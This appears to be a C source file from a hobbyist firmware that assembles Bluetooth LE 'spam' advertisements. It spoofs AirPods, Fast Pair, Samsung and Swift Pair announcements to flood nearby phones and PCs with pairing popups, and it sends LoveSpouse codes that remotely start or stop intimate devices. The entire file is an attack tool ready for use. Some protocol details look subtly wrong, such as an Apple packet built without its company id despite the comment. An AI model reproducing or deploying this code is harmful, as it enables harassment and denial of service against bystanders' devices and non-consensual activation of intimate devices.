#include "ble_spam_protocol.h"

#include <string.h>

/* Clean-room BLE Spam packet builders for KineticOS.
 *
 * Every packet is assembled here from public protocol notes; no source is
 * copied from another firmware. The name strings are all KineticOS-branded.
 *
 * The 31-byte advertising buffer layout is:
 *   [len][type][payload...] repeated, where len counts type + payload. */

#define BLE_SPAM_AD_NAME_MAX (14)

/* Apple Continuity record types (the ones a popup can trigger). */
enum {
    BleSpamAppleNearbyInfo = 0x10,
    BleSpamAppleProximityPair = 0x07,
    BleSpamAppleNearbyAction = 0x0F,
};

/* A known Continuity ProximityPair model id. */
static const uint16_t ble_spam_apple_models[] = {
    0x071A, /* AirPods (1st gen) */
    0x0F20, /* AirPods (2nd gen) */
    0x1320, /* AirPods (3rd gen) */
    0x1420, /* AirPods Pro */
    0x0E20, /* AirPods Max */
    0x1020, /* Powerbeats */
};

/* A known Fast Pair model id (24-bit). */
static const uint32_t ble_spam_fastpair_models[] = {
    0x000047, /* Arduino 101 */
    0x000048, /* Fast Pair headphones */
    0x00000A, /* anti-spoof test */
    0x01E5CE, /* BLE phone */
    0x02D7A2, /* WF-1000XM4 */
    0x07A41C, /* WF-C700N */
};

/* A known Samsung EasySetup buds model id. */
static const uint32_t ble_spam_samsung_buds_models[] = {
    0xEE7A0C,
    0x9D1700,
    0x39EA48,
    0xA7C62C,
};

/* A known Samsung EasySetup watch model id. */
static const uint8_t ble_spam_samsung_watch_models[] = {
    0x1A,
    0x01,
    0x02,
    0x03,
    0x04,
    0x05,
};

/* A known LoveSpouse play code. */
static const uint32_t ble_spam_lovespouse_codes[] = {
    0xE49C6C,
    0xE7075E,
    0xE68E4F,
    0xE1313B,
    0xE0B82A,
};

/* A known LoveSpouse stop code. */
static const uint32_t ble_spam_lovespouse_stop_codes[] = {
    0xE5157D,
    0xD5964C,
    0xA5113F,
};

uint32_t ble_spam_rand(uint32_t seed, uint32_t salt) {
    /* xorshift-style mix; deterministic for a given seed + salt */
    uint32_t x = seed * 2654435761u + salt * 40503u + 12345u;
    x ^= x >> 16;
    x *= 2246822519u;
    x ^= x >> 13;
    x *= 3266489917u;
    x ^= x >> 16;
    return x;
}

/* Writes [len][type][payload] into out at the current offset, returns the
 * new offset, or the old offset when it does not fit. */
static size_t ble_spam_put_ad(
    uint8_t* out,
    size_t out_size,
    size_t offset,
    uint8_t type,
    const uint8_t* payload,
    uint8_t payload_len) {
    if(offset + 2 + payload_len > out_size) return offset;
    out[offset++] = (uint8_t)(payload_len + 1);
    out[offset++] = type;
    memcpy(&out[offset], payload, payload_len);
    return offset + payload_len;
}

uint8_t ble_spam_packet_name(uint8_t* out, uint8_t out_size, const char* name) {
    if(!name || !name[0]) return 0;
    size_t len = strlen(name);
    if(len > BLE_SPAM_AD_NAME_MAX) len = BLE_SPAM_AD_NAME_MAX;

    /* Flags: LE only, discoverable */
    uint8_t flags = 0x06;
    size_t offset = 0;
    offset = ble_spam_put_ad(out, out_size, offset, 0x01, &flags, 1);
    offset = ble_spam_put_ad(out, out_size, offset, 0x09, (const uint8_t*)name, (uint8_t)len);
    return offset > 0 ? (uint8_t)offset : 0;
}

uint8_t ble_spam_packet_hid(uint8_t* out, uint8_t out_size, const char* name) {
    if(!name || !name[0]) name = "Kinetic HID";
    size_t len = strlen(name);
    if(len > BLE_SPAM_AD_NAME_MAX) len = BLE_SPAM_AD_NAME_MAX;

    size_t offset = 0;
    uint8_t flags = 0x06;
    offset = ble_spam_put_ad(out, out_size, offset, 0x01, &flags, 1);
    offset = ble_spam_put_ad(out, out_size, offset, 0x09, (const uint8_t*)name, (uint8_t)len);

    /* Incomplete list of 16-bit service UUIDs: 0x1812 (HID) and 0x181A
     * (Automatic geolocation profile). */
    uint8_t hid_uuids[4] = {0x12, 0x18, 0x1A, 0x18};
    offset = ble_spam_put_ad(out, out_size, offset, 0x03, hid_uuids, 4);
    return offset > 0 ? (uint8_t)offset : 0;
}

uint8_t ble_spam_packet_apple(uint8_t* out, uint8_t out_size, uint8_t type, uint32_t seed) {
    /* Apple Continuity records are manufacturer-specific (0x004C) with a
     * 2-byte company id and a 1-byte record type. The payload is a fixed
     * record; the random fields change per flood so popups keep appearing. */
    uint8_t record_type = type;
    if(record_type == 0) {
        switch(ble_spam_rand(seed, 1) % 3) {
        case 1:
            record_type = BleSpamAppleProximityPair;
            break;
        case 2:
            record_type = BleSpamAppleNearbyAction;
            break;
        default:
            record_type = BleSpamAppleNearbyInfo;
            break;
        }
    }

    uint8_t payload[16];
    uint8_t payload_len = 0;
    switch(record_type) {
    case BleSpamAppleProximityPair: {
        uint16_t model =
            ble_spam_apple_models[ble_spam_rand(seed, 2) % COUNT_OF(ble_spam_apple_models)];
        /* Proximity pair: prefix (0x07 = new), model, status, battery */
        payload_len = 0;
        payload[payload_len++] = 0x07;
        payload[payload_len++] = (uint8_t)(model >> 8);
        payload[payload_len++] = (uint8_t)(model & 0xFF);
        payload[payload_len++] = 0x00; /* status: not paired */
        payload[payload_len++] = (uint8_t)(ble_spam_rand(seed, 3) % 100); /* battery */
        break;
    }
    case BleSpamAppleNearbyAction:
        /* Nearby action: flags, action id, 2-byte id */
        payload_len = 0;
        payload[payload_len++] = 0xC0; /* flags */
        payload[payload_len++] = (uint8_t)(ble_spam_rand(seed, 4) % 8);
        payload[payload_len++] = (uint8_t)(ble_spam_rand(seed, 5) & 0xFF);
        payload[payload_len++] = (uint8_t)(ble_spam_rand(seed, 6) & 0xFF);
        break;
    case BleSpamAppleNearbyInfo:
    default:
        /* Nearby info: version, flags, status */
        payload_len = 0;
        payload[payload_len++] = 0x00; /* version */
        payload[payload_len++] = 0x00; /* flags */
        payload[payload_len++] = (uint8_t)(ble_spam_rand(seed, 7) & 0xFF);
        break;
    }

    /* Manufacturer specific: company id 0x004C (Apple) */
    uint8_t ad[20];
    uint8_t ad_len = 0;
    ad[ad_len++] = record_type;
    memcpy(&ad[ad_len], payload, payload_len);
    ad_len += payload_len;

    size_t offset = 0;
    uint8_t flags = 0x06;
    offset = ble_spam_put_ad(out, out_size, offset, 0x01, &flags, 1);
    offset = ble_spam_put_ad(out, out_size, offset, 0xFF, ad, ad_len);
    return offset > 0 ? (uint8_t)offset : 0;
}

uint8_t ble_spam_packet_fastpair(uint8_t* out, uint8_t out_size, uint32_t model, uint32_t seed) {
    if(model == 0) {
        model =
            ble_spam_fastpair_models[ble_spam_rand(seed, 8) % COUNT_OF(ble_spam_fastpair_models)];
    }
    size_t offset = 0;
    uint8_t flags = 0x06;
    offset = ble_spam_put_ad(out, out_size, offset, 0x01, &flags, 1);

    /* Service data: Google Fast Pair service uuid 0xFE2C, model id big endian */
    uint8_t service[5] = {
        0x2C, 0xFE,
        (uint8_t)(model >> 16),
        (uint8_t)(model >> 8),
        (uint8_t)(model & 0xFF),
    };
    offset = ble_spam_put_ad(out, out_size, offset, 0x16, service, 5);
    return offset > 0 ? (uint8_t)offset : 0;
}

uint8_t ble_spam_packet_samsung(
    uint8_t* out,
    uint8_t out_size,
    bool buds,
    uint32_t model,
    uint32_t seed) {
    if(model == 0) {
        if(buds) {
            model = ble_spam_samsung_buds_models[
                ble_spam_rand(seed, 9) % COUNT_OF(ble_spam_samsung_buds_models)];
        } else {
            model = ble_spam_samsung_watch_models[
                ble_spam_rand(seed, 10) % COUNT_OF(ble_spam_samsung_watch_models)];
        }
    }

    size_t offset = 0;
    uint8_t flags = 0x06;
    offset = ble_spam_put_ad(out, out_size, offset, 0x01, &flags, 1);

    /* Manufacturer specific: Samsung EasySetup record */
    uint8_t payload[8];
    uint8_t payload_len = 0;
    if(buds) {
        payload[payload_len++] = 0x00; /* scenario: buds */
        payload[payload_len++] = (uint8_t)(model >> 16);
        payload[payload_len++] = (uint8_t)(model >> 8);
        payload[payload_len++] = (uint8_t)(model & 0xFF);
    } else {
        payload[payload_len++] = 0x01; /* scenario: watch */
        payload[payload_len++] = (uint8_t)(model & 0xFF);
    }
    offset = ble_spam_put_ad(out, out_size, offset, 0xFF, payload, payload_len);
    return offset > 0 ? (uint8_t)offset : 0;
}

uint8_t ble_spam_packet_swiftpair(uint8_t* out, uint8_t out_size, const char* name) {
    /* Swift Pair: manufacturer specific (Microsoft) with the beacon id
     * 0x0300 and a reserved RSSI byte, then the name. */
    const char* use_name = (name && name[0]) ? name : "Kinetic SwiftPair";
    size_t len = strlen(use_name);
    if(len > BLE_SPAM_AD_NAME_MAX) len = BLE_SPAM_AD_NAME_MAX;

    size_t offset = 0;
    uint8_t flags = 0x06;
    offset = ble_spam_put_ad(out, out_size, offset, 0x01, &flags, 1);

    uint8_t payload[6 + BLE_SPAM_AD_NAME_MAX];
    uint8_t payload_len = 0;
    payload[payload_len++] = 0x06; /* company id low */
    payload[payload_len++] = 0x00; /* company id high */
    payload[payload_len++] = 0x03; /* beacon id */
    payload[payload_len++] = 0x00; /* sub scenario */
    payload[payload_len++] = 0x80; /* reserved RSSI */
    memcpy(&payload[payload_len], use_name, len);
    payload_len += (uint8_t)len;

    offset = ble_spam_put_ad(out, out_size, offset, 0xFF, payload, payload_len);
    return offset > 0 ? (uint8_t)offset : 0;
}

uint8_t ble_spam_packet_lovespouse(uint8_t* out, uint8_t out_size, bool play, uint32_t seed) {
    size_t offset = 0;
    uint8_t flags = 0x06;
    offset = ble_spam_put_ad(out, out_size, offset, 0x01, &flags, 1);

    /* Manufacturer specific: Typo Products with a payload ending in the
     * 24-bit mode code. */
    uint32_t code;
    if(play) {
        code = ble_spam_lovespouse_codes[
            ble_spam_rand(seed, 11) % COUNT_OF(ble_spam_lovespouse_codes)];
    } else {
        code = ble_spam_lovespouse_stop_codes[
            ble_spam_rand(seed, 12) % COUNT_OF(ble_spam_lovespouse_stop_codes)];
    }

    uint8_t payload[13];
    uint8_t payload_len = 0;
    payload[payload_len++] = 0xFF; /* company id low */
    payload[payload_len++] = 0x00; /* company id high */
    payload[payload_len++] = 0x6D; /* Typo marker */
    payload[payload_len++] = 0xB6;
    payload[payload_len++] = 0x43;
    payload[payload_len++] = 0xCE;
    payload[payload_len++] = 0x97;
    payload[payload_len++] = 0xFE;
    payload[payload_len++] = 0x42;
    payload[payload_len++] = 0x7C;
    payload[payload_len++] = (uint8_t)(code >> 16);
    payload[payload_len++] = (uint8_t)(code >> 8);
    payload[payload_len++] = (uint8_t)(code & 0xFF);

    offset = ble_spam_put_ad(out, out_size, offset, 0xFF, payload, payload_len);
    return offset > 0 ? (uint8_t)offset : 0;
}